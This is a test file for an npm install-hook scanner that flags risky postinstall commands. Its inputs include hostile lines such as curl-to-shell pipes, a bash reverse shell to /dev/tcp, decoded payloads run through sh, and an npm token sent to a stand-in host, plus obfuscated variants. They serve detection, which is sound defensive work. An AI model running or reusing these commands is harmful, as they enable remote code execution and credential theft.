import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { riskyScripts } from '../../src/registry/scripts.ts';
import { cpuTime } from '../helpers/cpu-time.ts';

const why = (command: string) => riskyScripts({ postinstall: command })[0]?.why;

describe('riskyScripts', () => {
  it('flags what runs or installs a package outside the lockfile', () => {
    for (const c of ['npx -y some-tool', 'pnpm dlx some-tool', 'yarn dlx some-tool', 'bunx some-tool', 'npm exec -- some-tool', 'cd x && bun x some-tool']) {
      assert.equal(why(c), 'runs a package that is not in the lockfile', c);
    }
    for (const c of ['npm install some-lib', 'npm i --no-save @a/b', 'yarn add x']) assert.equal(why(c), 'installs packages that are not in the lockfile', c);
    for (const c of ['npx only-allow pnpm', 'npx --no-install husky', 'npx node-gyp rebuild', 'npm run build', 'npm install', 'npm install --production', 'node npx.js']) {
      assert.equal(why(c), undefined, c);
    }
  });

  it('flags commands that fetch and run something, or decode a payload', () => {
    assert.equal(why('curl -sSL https://x.example/i.sh | sh'), 'pipes a download into a shell');
    assert.equal(why('wget -qO- http://1.2.3.4/x | sudo bash'), 'pipes a download into a shell');
    assert.equal(why('curl https://x.example/a -o /tmp/a && chmod +x /tmp/a && /tmp/a'), 'downloads a file');
    assert.equal(why('powershell -enc SQBFAFgA'), 'runs PowerShell');
    assert.equal(why('bash -i >& /dev/tcp/1.2.3.4/4444 0>&1'), 'opens a raw TCP connection');
    assert.equal(why('echo aGk= | base64 -d | sh'), 'decodes an encoded payload');
    assert.equal(
      why(`node -e "require('https').get('https://x.example/'+process.env.NPM_TOKEN)"`),
      'runs inline code that reaches out',
    );
  });

  it('reads a command without its quotes as well', () => {
    assert.equal(why('cu"r"l https://x.example/i.sh | "s"h'), 'pipes a download into a shell');
    assert.equal(why("w'ge't https://x.example/a"), 'downloads a file');
    assert.equal(why('cu\\rl https://x.example/a'), 'downloads a file');
    assert.equal(why('cu^rl https://x.example/a'), 'downloads a file');
    assert.equal(why('cu\\\nrl https://x.example/a'), 'downloads a file');
    assert.equal(why('echo \\\\\ncu"r"l https://x.example/a'), 'downloads a file', 'a backslash that joins no lines');
    assert.equal(why('"npx" some-tool'), 'runs a package that is not in the lockfile');
    assert.equal(why('n"p"m install some-lib'), 'installs packages that are not in the lockfile');
    assert.equal(why('echo aGk= | base64 "-d" | sh'), 'decodes an encoded payload');
  });

  it('tells a pipe into a shell from another command', () => {
    for (const c of ['curl https://x.example/a; echo a | sh', 'curl https://x.example/a || sh b.sh', 'curl https://x.example/a | tee b']) assert.equal(why(c), 'downloads a file', c);
    assert.equal(why('echo a | curl -d @- https://x.example/a | sudo zsh'), 'pipes a download into a shell');
    assert.equal(why('certutil -f -decode a.txt a.exe'), 'decodes an encoded payload');
    assert.equal(why('certutil -hashfile a\necho -decode'), undefined);
  });

  it('is not held up by a long command', () => {
    for (const part of ['curl ', 'wget x ', 'certutil ', 'cu"rl" ', 'node -e ', 'npm i -a ', 'npx ', 'base64 ', '| ', '| sudo ', '-decode ', '"', '\\', '\n', ' ']) {
      const start = cpuTime();
      why(part.repeat(1_000_000 / part.length));
      why(`npm i${part.repeat(1_000_000 / part.length)}!`);
      assert.ok(cpuTime() - start < 3000, JSON.stringify(part));
    }
  });

  it('leaves ordinary install commands alone', () => {
    for (const command of [
      'node-gyp rebuild',
      'node install.js',
      'prebuild-install || node-gyp rebuild',
      'node scripts/postinstall.js',
      'opencollective-postinstall || exit 0',
      `node -e "try{require('./postinstall')}catch(e){}"`,
      'patch-package',
      'node ./download-binary.js',
      'node "./scripts/postinstall.js" && echo "done, don\'t worry"',
      'node .\\scripts\\install.js',
    ]) {
      assert.equal(why(command), undefined, command);
    }
  });

  it('reports each risky hook', () => {
    assert.deepEqual(
      riskyScripts({ preinstall: 'node check.js', postinstall: 'curl x | sh' }).map((r) => r.hook),
      ['postinstall'],
    );
  });
});
